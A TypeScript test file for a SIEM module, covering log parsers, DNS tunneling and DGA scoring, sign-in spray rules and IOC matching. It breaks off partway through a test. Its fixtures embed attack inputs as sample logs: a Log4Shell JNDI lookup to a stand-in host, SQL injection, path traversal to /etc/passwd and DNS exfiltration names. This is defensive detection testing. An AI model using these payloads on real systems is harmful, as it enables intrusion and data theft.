import { createHash, randomUUID } from 'node:crypto';
import * as fc from 'fast-check';
import { describe, expect, it } from 'vitest';
import { computeEdrRawDigest, evaluateEdrEvents, type EdrEventInput } from './edr.js';
import {
  analyzeWafMitigationTelemetry,
  applySiemIocMatches,
  BUILTIN_SIEM_RULES,
  compileIocIndex,
  compileSiemRule,
  correlateCrossLayerAttackStory,
  detectSiemFormat,
  evaluateSiemRules,
  matchesSiemQuery,
  matchSiemIocs,
  parseDnsQueryLine,
  parseScmAuditLine,
  parseSiemBatch,
  parseSiemLine,
  parseSiemQuery,
  scoreDnsTunnelingAndDga,
  SIEM_BEHAVIORAL_FEATURE_NAMES,
  SIEM_MAX_BATCH_BYTES,
  SIEM_PARSER_FORMATS,
  SIEM_QUERY_ALLOWED_FIELDS,
  SIEM_SOURCE_TYPES,
  siemAndEdrToBehavioralWindow,
  siemCorrelationRuleFromRow,
  siemEventFromRow,
  siemIocFromRow,
  siemRecords,
  siemRollupHourlyFromRow,
  type NormalizedSiemEvent,
  type SiemCorrelationRule,
  type SiemIocEntry,
} from './siem.js';

function makeEdr(overrides: Partial<EdrEventInput>): EdrEventInput {
  const base = {
    producer: 'panoptes_ebpf' as const,
    event_kind: 'process_exec' as const,
    host: 'api-prod-01.northwind.example',
    observed_at: '2026-12-28T12:00:05.000Z',
    severity: 'info' as const,
    pid: 200,
    ppid: 1,
    uid: 33,
    gid: 33,
    comm: 'nginx',
    ...overrides,
  };
  return {
    ...base,
    raw_digest: overrides.raw_digest ?? computeEdrRawDigest(base),
  };
}

describe('10 zero-ReDoS linear-time SIEM parsers', () => {
  it('exposes 13 source types and 10 parser formats', () => {
    expect(SIEM_SOURCE_TYPES).toHaveLength(13);
    expect(SIEM_SOURCE_TYPES).toContain('dns_query');
    expect(SIEM_SOURCE_TYPES).toContain('scm_audit');
    expect(SIEM_PARSER_FORMATS).toHaveLength(10);
    expect(SIEM_PARSER_FORMATS).toContain('dns_query');
    expect(SIEM_PARSER_FORMATS).toContain('scm_audit');
  });
  it('detects and parses OCSF 1.3.0 JSON', () => {
    const line = JSON.stringify({
      time: 1798459200000,
      class_uid: 4002,
      category_uid: 4,
      category_name: 'Network Activity',
      activity_id: 1,
      activity_name: 'HTTP Activity',
      severity_id: 4,
      status_id: 2,
      status: 'denied',
      message: `Blocked suspicious request with token=${['ghp', '1234567890abcdefghij'].join('_')}`,
      metadata: { version: '1.3.0', product: { name: 'Northwind Edge' } },
      actor: { user: { email_addr: 'alice@northwind.example' } },
      device: { hostname: 'edge-01.northwind.example' },
      src_endpoint: { ip: '198.51.100.14' },
      http_request: {
        http_method: 'GET',
        url: { path: '/api/v1/users?id=1%27%20or%201%3d1' },
        user_agent: 'sqlmap/1.8',
      },
      http_response: { code: 403 },
      attacks: [{ technique: { uid: 'T1190' } }],
    });
    expect(detectSiemFormat(line)).toBe('ocsf');
    const res = parseSiemLine(line);
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.source_type).toBe('ocsf');
    expect(res.event.severity).toBe('high');
    expect(res.event.outcome).toBe('denied');
    expect(res.event.src_ip).toBe('198.51.100.14');
    expect(res.event.mitre_techniques).toContain('T1190');
    expect(res.event.message).not.toContain(['ghp', '1234567890abcdefghij'].join('_'));
  });

  it('parses ArcSight CEF with escaped pipes, equals, and syslog prefix', () => {
    const line =
      '<134>Dec 28 12:00:00 fw-01.northwind.example CEF:0|Acme|WAF\\|Edge|2.1|SQLI-01|SQLi\\|Probe|8|src=203.0.113.10 dst=192.0.2.5 dhost=api.northwind.example suser=guest act=block requestMethod=POST request=/api/v1/login?q\\=1\\=1 msg=Blocked SQLi\\nprobe';
    expect(detectSiemFormat(line)).toBe('cef');
    const res = parseSiemLine(line, { defaultTimestamp: '2026-12-28T12:00:00.000Z' });
    expect(res.ok).toBe(true);
    if (!res.ok) return;
    expect(res.event.source_type).toBe('cef');
    expect(res.event.severity).toBe('high');
    expect(res.event.outcome).toBe('blocked');
    expect(res.event.waf_action).toBe('block');
    expect(res.event.src_ip).toBe('203.0.113.10');
    expect(res.event.http_path).toBe('/api/v1/login?q=1=1');
    expect(res.event.attrs.cef_product).toBe('WAF|Edge');
  });

  it('parses RFC 5424 structured syslog and RFC 3164 auth syslog', () => {
    const rfc5424 =
      '<34>1 2026-12-28T12:00:00.000Z bastion-01.northwind.example sshd 1234 ID47 [meta@32473 env="prod" note="quoted \\"val\\""] Failed password for invalid user admin from 198.51.100.99 port 51234 ssh2';
    expect(detectSiemFormat(rfc5424)).toBe('syslog');
    const r1 = parseSiemLine(rfc5424);
    expect(r1.ok).toBe(true);
    if (r1.ok) {
      expect(r1.event.severity).toBe('critical');
      expect(r1.event.actor).toBe('admin');
      expect(r1.event.src_ip).toBe('198.51.100.99');
      expect(r1.event.outcome).toBe('denied');
      expect(r1.event.tags).toContain('auth_failure');
    }

    const rfc3164 =
      '<38>Dec 28 12:01:00 bastion-01.northwind.example sshd[4412]: Accepted publickey for alice from 198.51.100.5 port 44122 ssh2';
    expect(detectSiemFormat(rfc3164)).toBe('syslog');
    const r2 = parseSiemLine(rfc3164, { defaultYear: 2026 });
    expect(r2.ok).toBe(true);
    if (r2.ok) {
      expect(r2.event.actor).toBe('alice');
      expect(r2.event.outcome).toBe('success');
      expect(r2.event.observed_at).toBe('2026-12-28T12:01:00.000Z');
    }
  });

  it('parses AWS CloudTrail, GCP Audit, and Azure Activity cloud_audit events', () => {
    const aws = JSON.stringify({
      eventTime: '2026-12-28T12:02:00Z',
      eventSource: 'cloudtrail.amazonaws.com',
      eventName: 'StopLogging',
      awsRegion: 'us-east-1',
      sourceIPAddress: '203.0.113.44',
      userAgent: 'aws-cli/2.15',
      userIdentity: { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/deploy' },
      requestParameters: { name: 'org-trail' },
    });
    const gcp = JSON.stringify({
      timestamp: '2026-12-28T12:03:00Z',
      logName: 'projects/northwind/logs/cloudaudit.googleapis.com%2Factivity',
      severity: 'NOTICE',
      protoPayload: {
        serviceName: 'storage.googleapis.com',
        methodName: 'storage.setIamPolicy',
        authenticationInfo: { principalEmail: 'ops@northwind.example' },
        requestMetadata: { callerIp: '198.51.100.20' },
        resourceName: 'projects/_/buckets/ledger-exports',
        request: { policy: { bindings: [{ members: ['allUsers'] }] } },
        status: { code: 0 },
      },
    });
    const azure = JSON.stringify({
      time: '2026-12-28T12:04:00Z',
      operationName: { value: 'Microsoft.Authorization/roleAssignments/write' },
      category: 'Administrative',
      level: 'Warning',
      resultType: 'Success',
      caller: 'admin@northwind.example',
      callerIpAddress: '198.51.100.21',
      resourceId: '/subscriptions/0000/resourceGroups/prod',
    });

    const batch = parseSiemBatch([aws, gcp, azure]);
    expect(batch.events).toHaveLength(3);
    expect(batch.events[0]?.severity).toBe('critical');
    expect(batch.events[0]?.mitre_techniques).toContain('T1562.008');
    expect(batch.events[1]?.tags).toContain('public_exposure');
    expect(batch.events[2]?.source_name).toBe('azure_activity');
  });

  it('parses Cloudflare JSON, AWS WAFv2 JSON, NGINX JSON, and NGINX CLF waf_http logs', () => {
    const cf = JSON.stringify({
      RayID: '8f1234567890abcd',
      EdgeStartTimestamp: '2026-12-28T12:05:00Z',
      ClientIP: '198.51.100.77',
      ClientCountry: 'US',
      ClientRequestHost: 'api.northwind.example',
      ClientRequestMethod: 'GET',
      ClientRequestURI: '/api/v1/orders?id=1%20UNION%20SELECT%201',
      ClientRequestUserAgent: 'Mozilla/5.0',
      EdgeResponseStatus: 403,
      Action: 'block',
      RuleID: 'waf-sqli-orders',
      JA3Hash: 'a'.repeat(32),
    });
    const awsWaf = JSON.stringify({
      timestamp: 1798459560000,
      webaclId: 'arn:aws:wafv2:us-east-1:111122223333:regional/webacl/edge/1',
      terminatingRuleId: 'waf-rce-01',
      action: 'COUNT',
      httpRequest: {
        clientIp: '203.0.113.88',
        country: 'DE',
        uri: '/api/v1/search',
        args: 'q=${jndi:ldap://evil.example/a}',
        httpMethod: 'GET',
        headers: [
          { name: 'Host', value: 'api.northwind.example' },
          { name: 'User-Agent', value: 'nuclei/3.2' },
        ],
      },
    });
    const nginxJson = JSON.stringify({
      time_iso8601: '2026-12-28T12:07:00Z',
      remote_addr: '198.51.100.78',
      host: 'api.northwind.example',
      request_method: 'GET',
      request_uri: '/.env',
      status: 404,
      http_user_agent: 'curl/8.5',
    });
    const nginxClf =
      '198.51.100.79 - - [28/Dec/2026:12:08:00 +0000] "GET /api/v1/files?p=../../etc/passwd HTTP/1.1" 403 512 "-" "curl/8.5" waf_action=block waf_rule=nginx-lfi-1 host=api.northwind.example';

    const batch = parseSiemBatch([cf, awsWaf, nginxJson, nginxClf]);
    expect(batch.rejected).toHaveLength(0);
    expect(batch.events).toHaveLength(4);
    expect(batch.events[0]?.waf_action).toBe('block');
    expect(batch.events[0]?.tags).toContain('sqli');
    expect(batch.events[0]?.attrs.ja3).toBe('a'.repeat(32));
    expect(batch.events[1]?.waf_action).toBe('count');
    expect(batch.events[1]?.tags).toContain('rce');
    expect(batch.events[2]?.tags).toContain('sensitive_probe');
    expect(batch.events[3]?.waf_rule_id).toBe('nginx-lfi-1');
    expect(batch.events[3]?.tags).toContain('path_traversal');
  });

  it('parses Kubernetes audit.k8s.io/v1 JSON events and CloudTrail Records envelopes', () => {
    const k8s = JSON.stringify({
      apiVersion: 'audit.k8s.io/v1',
      kind: 'Event',
      auditID: 'audit-123',
      stage: 'ResponseComplete',
      requestReceivedTimestamp: '2026-12-28T12:10:00.000Z',
      verb: 'create',
      requestURI: '/apis/rbac.authorization.k8s.io/v1/clusterrolebindings',
      user: { username: 'dev-user@northwind.example' },
      sourceIPs: ['198.51.100.90'],
      userAgent: 'kubectl/v1.31',
      objectRef: { resource: 'clusterrolebindings', name: 'backdoor-cluster-admin' },
      requestObject: { roleRef: { name: 'cluster-admin' } },
      responseStatus: { code: 201 },
    });
    expect(detectSiemFormat(k8s)).toBe('k8s_audit');
    const parsed = parseSiemLine(k8s);
    expect(parsed.ok).toBe(true);
    if (parsed.ok) {
      expect(parsed.event.severity).toBe('critical');
      expect(parsed.event.tags).toContain('k8s_cluster_admin_binding');
    }

    const ctEnvelope = JSON.stringify({
      Records: [
        {
          eventTime: '2026-12-28T12:11:00Z',
          eventSource: 'signin.amazonaws.com',
          eventName: 'ConsoleLogin',
          sourceIPAddress: '203.0.113.50',
          userIdentity: { type: 'Root', arn: 'arn:aws:iam::111122223333:root' },
        },
      ],
    });
    const envBatch = parseSiemBatch(ctEnvelope);
    expect(envBatch.events).toHaveLength(1);
    expect(envBatch.events[0]?.tags).toContain('root_account');
  });

  it('scores DNS tunneling and DGA deterministically and parses Route53, Cloudflare Gateway, CoreDNS, BIND, and Zeek dns_query logs', () => {
    const benignScore = scoreDnsTunnelingAndDga('api.northwind.example.');
    expect(benignScore.qname).toBe('api.northwind.example');
    expect(benignScore.dns_tunneling_suspect).toBe(false);
    expect(benignScore.dga_suspect).toBe(false);

    const cdnBenign = scoreDnsTunnelingAndDga('cdn-assets-us-east-1.northwind.example');
    expect(cdnBenign.dns_tunneling_suspect).toBe(false);
    expect(cdnBenign.dga_suspect).toBe(false);

    const tunnelScore = scoreDnsTunnelingAndDga(
      '4a6f686e446f653a73656372657431323334353637383930.exfil.evil.example'
    );
    expect(tunnelScore.dns_tunneling_suspect).toBe(true);
    expect(tunnelScore.subdomain_entropy).toBeGreaterThan(3.4);
    expect(tunnelScore.max_label_length).toBe(48);
    expect(tunnelScore.total_length).toBeGreaterThan(60);

    const highEntropyTunnel = scoreDnsTunnelingAndDga(
      'mzxw6ytboi2ge3dfoj2xi4t.kjsdf9823lkjdf09823.tun.bad.example'
    );
    expect(highEntropyTunnel.dns_tunneling_suspect).toBe(true);
    expect(highEntropyTunnel.subdomain_entropy).toBeGreaterThan(4.0);

    const dgaScore = scoreDnsTunnelingAndDga('xkqzmptvwr92k7.example');
    expect(dgaScore.dga_suspect).toBe(true);
    expect(dgaScore.consonant_ratio).toBeGreaterThanOrEqual(0.85);
    expect(dgaScore.digit_ratio).toBeGreaterThan(0.15);

    const route53 = JSON.stringify({
      version: '1.100000',
      account_id: '111122223333',
      vpc_id: 'vpc-012345',
      query_timestamp: '2026-12-28T12:20:00Z',
      query_name: '4a6f686e446f653a73656372657431323334353637383930.exfil.evil.example.',
      query_type: 'TXT',
      rcode: 'NOERROR',
      srcaddr: '198.51.100.51',
      transport: 'UDP',
    });
    const cfDns = JSON.stringify({
      Datetime: '2026-12-28T12:20:05Z',
      QueryName: 'xkqzmptvwr92k7.example',
      QueryType: 'A',
      RCode: 'NXDOMAIN',
      SrcIP: '198.51.100.52',
      DstIP: '1.1.1.1',
      ResolverDecision: 'blocked',
      PolicyName: 'dga-block',
      Email: 'ops@northwind.example',
    });
    const corednsText =
      '2026-12-28T12:20:10Z [INFO] 198.51.100.53:54321 - 12345 "TXT IN mzxw6ytboi2ge3dfoj2xi4t.kjsdf9823lkjdf09823.tun.bad.example. udp 80 false 512" NOERROR qr,rd,ra 61 0.0012s';
    const bindText =
      '28-Dec-2026 12:20:15.250 queries: info: client @0x7f1234 198.51.100.54#49152 (api.northwind.example): query: api.northwind.example IN A + (192.0.2.53)';
    const zeekPipe =
      'dns_query|2026-12-28T12:20:20Z|198.51.100.55|qz7xkm9pvw3b.example|A|NXDOMAIN|192.0.2.53';

    expect(detectSiemFormat(route53)).toBe('dns_query');
    expect(detectSiemFormat(cfDns)).toBe('dns_query');
    expect(detectSiemFormat(corednsText)).toBe('dns_query');
    expect(detectSiemFormat(bindText)).toBe('dns_query');
    expect(detectSiemFormat(zeekPipe)).toBe('dns_query');

    const batch = parseSiemBatch([route53, cfDns, corednsText, bindText, zeekPipe]);
    expect(batch.rejected).toHaveLength(0);
    expect(batch.events).toHaveLength(5);

    expect(batch.events[0]?.source_type).toBe('dns_query');
    expect(batch.events[0]?.source_name).toBe('route53_resolver');
    expect(batch.events[0]?.tags).toContain('dns_tunneling_suspect');
    expect(batch.events[0]?.mitre_techniques).toContain('T1071.004');

    expect(batch.events[1]?.source_name).toBe('cloudflare_gateway_dns');
    expect(batch.events[1]?.outcome).toBe('blocked');
    expect(batch.events[1]?.tags).toContain('dga_suspect');
    expect(batch.events[1]?.tags).toContain('nxdomain');
    expect(batch.events[1]?.mitre_techniques).toContain('T1568.002');

    expect(batch.events[2]?.source_name).toBe('coredns');
    expect(batch.events[2]?.tags).toContain('dns_tunneling_suspect');

    expect(batch.events[3]?.source_name).toBe('bind_dns');
    expect(batch.events[3]?.observed_at).toBe('2026-12-28T12:20:15.250Z');
    expect(batch.events[3]?.severity).toBe('info');
    expect(batch.events[3]?.tags).not.toContain('dns_tunneling_suspect');

    expect(batch.events[4]?.source_name).toBe('zeek_dns');
    expect(batch.events[4]?.tags).toContain('dga_suspect');

    // Direct parseDnsQueryLine validation
    const directRes = parseDnsQueryLine(route53);
    expect(directRes.ok).toBe(true);
  });

  it('parses GitHub Org/Enterprise and GitLab scm_audit JSON with automatic MITRE mapping', () => {
    const ghBranch = JSON.stringify({
      '@timestamp': 1798460000000,
      action: 'protected_branch.destroy',
      actor: 'compromised-dev',
      org: 'northwind',
      repo: 'northwind/api-service',
      actor_ip: '198.51.100.70',
      branch: 'main',
    });
    const ghDeployKey = JSON.stringify({
      '@timestamp': 1798460010000,
      action: 'deploy_key.create',
      actor: 'compromised-dev',
      org: 'northwind',
      repo: 'northwind/api-service',
      actor_ip: '198.51.100.70',
    });
    const ghSecretDisable = JSON.stringify({
      '@timestamp': 1798460020000,
      action: 'org.secret_scanning_push_protection_disable',
      actor: 'compromised-admin',
      org: 'northwind',
      actor_ip: '198.51.100.70',
    });
    const glAudit = JSON.stringify({
      created_at: '2026-12-28T12:25:00Z',
      event_type: 'ci_variable_updated',
      author_name: 'Alice Ops',
      author_username: 'alice-ops',
      entity_type: 'Project',
      entity_path: 'northwind/ledger-core',
      ip_address: '203.0.113.71',
      details: { custom_message: 'Updated DEPLOY_TOKEN CI variable' },
    });

    expect(detectSiemFormat(ghBranch)).toBe('scm_audit');
    expect(detectSiemFormat(glAudit)).toBe('scm_audit');

    const r1 = parseScmAuditLine(ghBranch);
    expect(r1.ok).toBe(true);
    if (r1.ok) {
      expect(r1.event.source_type).toBe('scm_audit');
      expect(r1.event.source_name).toBe('github_audit');
      expect(r1.event.severity).toBe('critical');
      expect(r1.event.tags).toContain('branch_protection_disabled');
      expect(r1.event.mitre_techniques).toContain('T1195.002');
      expect(r1.event.target).toBe('northwind/api-service');
    }

    const r2 = parseScmAuditLine(ghDeployKey);
    expect(r2.ok).toBe(true);
    if (r2.ok) {
      expect(r2.event.tags).toContain('scm_deploy_key_or_token');
      expect(r2.event.mitre_techniques).toContain('T1098.004');
    }

    const r3 = parseScmAuditLine(ghSecretDisable);
    expect(r3.ok).toBe(true);
    if (r3.ok) {
      expect(r3.event.severity).toBe('critical');
      expect(r3.event.tags).toContain('scm_secret_tamper');
      expect(r3.event.mitre_techniques).toContain('T1562.001');
    }

    const r4 = parseScmAuditLine(glAudit);
    expect(r4.ok).toBe(true);
    if (r4.ok) {
      expect(r4.event.source_name).toBe('gitlab_audit');
      expect(r4.event.actor).toBe('alice-ops');
      expect(r4.event.target).toBe('northwind/ledger-core');
      expect(r4.event.tags).toContain('scm_secret_tamper');
      expect(r4.event.mitre_techniques).toContain('T1552.001');
    }
  });
});

describe('sign-in failures', () => {
  const people = Array.from({ length: 12 }, (_, i) => `person-${i + 1}`);
  const time = (i: number) => new Date(Date.parse('2026-12-28T12:00:00Z') + i * 20_000);
  const consoleSignIn = (
    name: string,
    i: number,
    ip: string,
    result: 'Failure' | 'Success' = 'Failure'
  ) =>
    JSON.stringify({
      eventVersion: '1.08',
      userIdentity: { type: 'IAMUser', accountId: '111122223333', accessKeyId: '', userName: name },
      eventTime: time(i).toISOString(),
      eventSource: 'signin.amazonaws.com',
      eventName: 'ConsoleLogin',
      awsRegion: 'us-east-1',
      sourceIPAddress: ip,
      ...(result === 'Failure' ? { errorMessage: 'Failed authentication' } : {}),
      requestParameters: null,
      responseElements: { ConsoleLogin: result },
      additionalEventData: { MobileVersion: 'No', MFAUsed: 'No' },
      eventType: 'AwsConsoleSignIn',
      recipientAccountId: '111122223333',
    });
  const ocsfSignIn = (name: string, i: number, ip: string, extra: Record<string, unknown> = {}) =>
    JSON.stringify({
      class_uid: 3002,
      category_uid: 3,
      activity_id: 1,
      activity_name: 'Logon',
      severity_id: 1,
      status_id: 2,
      time: time(i).getTime(),
      metadata: { version: '1.3.0', product: { name: 'Northwind Identity' } },
      user: { name, uid: `uid-${name}` },
      src_endpoint: { ip },
      dst_endpoint: { hostname: 'sign-in.northwind.example' },
      ...extra,
    });
  const firedBy = (lines: string[]) =>
    evaluateSiemRules(parseSiemBatch(lines).events, BUILTIN_SIEM_RULES.map(compileSiemRule)).map(
      (match) => match.rule_key
    );

  it.each([
    ['AWS console', consoleSignIn],
    ['OCSF', ocsfSignIn],
  ])('detects a spray across 12 users from %s sign-in failures', (_source, signIn) => {
    const lines = people.map((name, i) => signIn(name, i, '203.0.113.90'));
    const { events } = parseSiemBatch(lines);
    expect(events.map((ev) => ev.outcome)).toEqual(people.map(() => 'failure'));
    expect(events.map((ev) => ev.actor?.replace('arn:aws:iam::111122223333:user/', ''))).toEqual(
      people
    );
    for (const ev of events) {
      expect(ev.tags).toEqual(expect.arrayContaining(['auth', 'auth_failure']));
    }
    expect(firedBy(lines)).toEqual(['siem:single_ip_credential_spray']);
  });

  it.each([
    ['the empty subject of a Windows network logon', { name: '-', uid: 'S-1-0-0' }],
    ['the server that asked', { name: 'WEB01$' }],
  ])('counts the accounts under attack in OCSF records, not %s', (_requester, user) => {
    const lines = people.map((name, i) => ocsfSignIn(name, i, '203.0.113.90', { actor: { user } }));
    expect(parseSiemBatch(lines).events.map((ev) => ev.actor)).toEqual(people);
    expect(firedBy(lines)).toEqual(['siem:single_ip_credential_spray']);
  });

  it('falls back to the requester when an OCSF sign-in names no account', () => {
    const [signIn, other] = parseSiemBatch([
      ocsfSignIn('', 0, '203.0.113.90', { user: { type_id: 0 }, actor: { user: { name: 'svc' } } }),
      ocsfSignIn('target', 0, '203.0.113.90', {
        class_uid: 3001,
        actor: { user: { name: 'admin-1' } },
      }),
    ]).events;
    expect(signIn!.actor).toBe('svc');
    expect(other!.actor).toBe('admin-1');
  });

  it.each([
    [
      'a sign-in page',
      {
        dst_endpoint: { hostname: 'sign-in.northwind.example' },
        http_request: { http_method: 'POST', url: { path: '/login' } },
      },
    ],
    ['a Windows server', { device: { hostname: 'web01.northwind.example' }, dst_endpoint: {} }],
  ])('detects one account attacked from many addresses on %s', (_place, extra) => {
    const lines = Array.from({ length: 60 }, (_, i) =>
      ocsfSignIn('owner', i % 12, `198.51.100.${(i % 40) + 1}`, { ...extra, status_code: `${i}` })
    );
    expect(parseSiemBatch(lines).events).toHaveLength(60);
    expect(firedBy(lines)).toEqual(['siem:distributed_waf_idp_brute_force']);
  });

  it('counts an OCSF sign-in that a policy refused as a failure', () => {
    for (const refused of [
      { status_id: 0, action_id: 2 },
      { status_id: 2, action_id: 2, disposition_id: 2 },
      { status_id: 0, disposition_id: 2 },
    ]) {
      const lines = people.map((name, i) => ocsfSignIn(name, i, '203.0.113.90', refused));
      expect(parseSiemBatch(lines).events[0]!.tags).toContain('auth_failure');
      expect(firedBy(lines)).toEqual(['siem:single_ip_credential_spray']);
    }
  });

  it('stays quiet when people sign in, or mistype a password on their own machines', () => {
    expect(
      firedBy(people.map((name, i) => consoleSignIn(name, i, '203.0.113.90', 'Success')))
    ).toEqual([]);
    expect(firedBy(people.map((name, i) => consoleSignIn(name, i, `198.51.100.${i + 1}`)))).toEqual(
      []
    );
    expect(firedBy(people.map((name, i) => ocsfSignIn(name, i, `198.51.100.${i + 1}`)))).toEqual(
      []
    );
  });

  it('reads the result of an MFA check, and leaves a logoff untagged', () => {
    const [mfa, logoff] = parseSiemBatch([
      JSON.stringify({
        eventTime: '2026-12-28T12:00:00Z',
        eventSource: 'signin.amazonaws.com',
        eventName: 'CheckMfa',
        userIdentity: { type: 'IAMUser', userName: 'person-1' },
        responseElements: { CheckMfa: 'Failure' },
      }),
      ocsfSignIn('person-1', 0, '203.0.113.90', { activity_id: 2, activity_name: 'Logoff' }),
    ]).events;
    expect(mfa!.outcome).toBe('failure');
    expect(logoff!.tags).toEqual(['ocsf']);
  });
});

/** What one listed value does to one event. */
const iocRuleHits = (
  event: NormalizedSiemEvent,
  value: string,
  type: 'ip' | 'user_agent' | 'domain' = 'ip'
) => {
  const marked = applySiemIocMatches(
    [event],
    matchSiemIocs(
      [event],
      [
        {
          ioc_type: type,
          ioc_value: value,
          severity: 'high',
          confidence: 90,
          source: 'northwind-feed',
        },
      ]
    )
  );
  const rule = BUILTIN_SIEM_RULES.filter(
    ({ rule_key }) => rule_key === 'siem:egress_or_dns_ioc_hit'
  );
  return {
    inbound: marked[0]!.tags.includes('ioc_hit_inbound'),
    matches: evaluateSiemRules(marked, rule.map(compileSiemRule)).length,
  };
};

describe('a call that the cloud or the cluster denied to a listed address', () => {
  const read = (record: Record<string, unknown>) => {
    const res = parseSiemLine(JSON.stringify(record));
    if (!res.ok) throw new Error(res.reason);
    expect(res.event.outcome).toBe('denied');
    return iocRuleHits(res.event, '203.0.113.66');
  };
  const listSecrets = (extra: Record<string, unknown>, code = 403) => ({
    kind: 'Event',
    apiVersion: 'audit.k8s.io/v1',
    auditID: 'denied-1',
    requestReceivedTimestamp: '2026-12-28T12:00:00Z',
    verb: 'list',
    sourceIPs: ['203.0.113.66'],
    objectRef: { resource: 'secrets', namespace: 'demo' },
    responseStatus: { code },
    ...extra,
  });

  it.each([
    [
      'AWS',
      {
        eventTime: '2026-12-28T12:00:00Z',
        eventSource: 's3.amazonaws.com',
        eventName: 'ListBuckets',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.66',
        userIdentity: {
          type: 'IAMUser',
          arn: 'arn:aws:iam::111122223333:user/northwind-deploy',
        },
        errorCode: 'AccessDenied',
      },
    ],
    [
      'Google Cloud',
      {
        timestamp: '2026-12-28T12:00:00Z',
        protoPayload: {
          serviceName: 'storage.googleapis.com',
          methodName: 'storage.buckets.list',
          authenticationInfo: { principalEmail: 'deploy@northwind.example' },
          requestMetadata: { callerIp: '203.0.113.66' },
          status: { code: 7 },
        },
      },
    ],
    [
      // A missing name can be redaction, so it doesn't mean anonymous.
      'Google Cloud, without a name',
      {
        timestamp: '2026-12-28T12:00:00Z',
        protoPayload: {
          serviceName: 'storage.googleapis.com',
          methodName: 'storage.objects.get',
          requestMetadata: { callerIp: '203.0.113.66' },
          status: { code: 7 },
        },
      },
    ],
    [
      'Google Kubernetes Engine, without a name',
      {
        timestamp: '2026-12-28T12:00:00Z',
        protoPayload: {
          serviceName: 'k8s.io',
          methodName: 'io.k8s.core.v1.secrets.list',
          resourceName: 'core/v1/namespaces/demo/secrets',
          requestMetadata: { callerIp: '203.0.113.66' },
          status: { code: 7 },
        },
      },
    ],
    [
      'Kubernetes',
      listSecrets({ user: { username: 'system:serviceaccount:demo:northwind-deploy' } }),
    ],
    [
      'Kubernetes, as someone else',
      listSecrets({
        user: { username: 'system:serviceaccount:demo:northwind-deploy' },
        impersonatedUser: { username: 'system:anonymous' },
      }),
    ],
  ])('opens a case, because the caller can be signed in: %s', (_name, record) => {
    expect(read(record)).toEqual({ inbound: false, matches: 1 });
  });

  it.each([
    [
      'AWS, anonymous',
      {
        eventTime: '2026-12-28T12:00:00Z',
        eventSource: 's3.amazonaws.com',
        eventName: 'GetObject',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.66',
        userIdentity: { type: 'AWSAccount', principalId: '', accountId: 'anonymous' },
        errorCode: 'AccessDenied',
        requestParameters: { bucketName: 'northwind-public' },
      },
    ],
    ['Kubernetes, anonymous', listSecrets({ user: { username: 'system:anonymous' } })],
    ['Kubernetes, without a valid token', listSecrets({ user: {} }, 401)],
  ])('opens nothing for a caller that is not signed in: %s', (_name, record) => {
    expect(read(record)).toEqual({ inbound: true, matches: 0 });
  });
});

describe('a read that needs no sign-in, by a listed address', () => {
  const read = (record: Record<string, unknown>) => {
    const res = parseSiemLine(JSON.stringify(record));
    if (!res.ok) throw new Error(res.reason);
    expect(res.event.outcome).toBe('success');
    return iocRuleHits(res.event, '203.0.113.66');
  };
  const s3 = (eventName: string, userIdentity: Record<string, unknown>) => ({
    eventTime: '2026-12-28T12:00:00Z',
    eventSource: 's3.amazonaws.com',
    eventName,
    awsRegion: 'us-east-1',
    sourceIPAddress: '203.0.113.66',
    userIdentity,
    requestParameters: { bucketName: 'northwind-public' },
  });
  const k8s = (username: string, extra: Record<string, unknown>) => ({
    kind: 'Event',
    apiVersion: 'audit.k8s.io/v1',
    auditID: 'public-1',
    requestReceivedTimestamp: '2026-12-28T12:00:00Z',
    verb: 'get',
    sourceIPs: ['203.0.113.66'],
    user: { username },
    responseStatus: { code: 200 },
    ...extra,
  });
  const anonymous = { type: 'AWSAccount', principalId: '', accountId: 'anonymous' };
  const clusterInfo = { resource: 'configmaps', namespace: 'kube-public', name: 'cluster-info' };

  it.each([
    ['a public S3 object', s3('GetObject', anonymous)],
    ['a public S3 bucket', s3('ListObjects', anonymous)],
    ['a Kubernetes version page', k8s('system:anonymous', { requestURI: '/version' })],
    ['the public cluster info', k8s('system:anonymous', { objectRef: clusterInfo })],
  ])('opens nothing for %s', (_name, record) => {
    expect(read(record)).toEqual({ inbound: true, matches: 0 });
  });

  it.each([
    ['an anonymous S3 upload', s3('PutObject', anonymous)],
    [
      'an S3 object read with an account',
      s3('GetObject', { type: 'IAMUser', arn: 'arn:aws:iam::111122223333:user/northwind-deploy' }),
    ],
    [
      'anonymous access to a secret',
      k8s('system:anonymous', { objectRef: { resource: 'secrets', namespace: 'demo' } }),
    ],
    ['anonymous access to the node logs', k8s('system:anonymous', { requestURI: '/logs/' })],
    [
      'the version page read with an account',
      k8s('system:serviceaccount:demo:northwind-deploy', { requestURI: '/version' }),
    ],
  ])('still opens a case for %s', (_name, record) => {
    expect(read(record)).toEqual({ inbound: false, matches: 1 });
  });
});

describe('a web request that names a listed site', () => {
  const event = (line: string | Record<string, unknown>) => {
    const res = parseSiemLine(typeof line === 'string' ? line : JSON.stringify(line));
    if (!res.ok) throw new Error(res.reason);
    return res.event;
  };
  const listed = 'c2.example.net';
  const inbound = { inbound: true, matches: 0 };
  const hit = { inbound: false, matches: 1 };

  // Anyone can send any Host header to a public site.
  it.each([
    ['allow', 200],
    ['block', 403],
  ])('opens nothing in a web firewall log, action %s', (Action, EdgeResponseStatus) => {
    const request = event({
      RayID: 'ray-host',
      EdgeStartTimestamp: '2026-12-28T12:00:00Z',
      ClientIP: '198.51.100.9',
      ClientRequestHost: listed,
      ClientRequestMethod: 'GET',
      ClientRequestURI: '/',
      EdgeResponseStatus,
      Action,
    });
    expect(request.host).toBe(listed);
    expect(iocRuleHits(request, listed, 'domain')).toEqual(inbound);
  });

  const ocsf = (ip: string, connection_info?: Record<string, unknown>) =>
    event({
      class_uid: 4002,
      category_uid: 4,
      activity_id: 3,
      severity_id: 1,
      status_id: 1,
      time: '2026-12-28T12:00:00Z',
      src_endpoint: { ip },
      dst_endpoint: { hostname: listed },
      http_request: { http_method: 'GET', url: { path: '/' }, user_agent: 'examplescan/1.0' },
      connection_info,
    });
  const cef = (src: string, extra = '') =>
    event(
      `CEF:0|Northwind|Edge|1.0|100|Request|3|rt=1798459200000 src=${src} dhost=${listed} requestMethod=GET request=/ requestClientApplication=examplescan/1.0 act=allow${extra}`
    );

  it.each([
    ['OCSF, from outside', ocsf('198.51.100.9'), inbound],
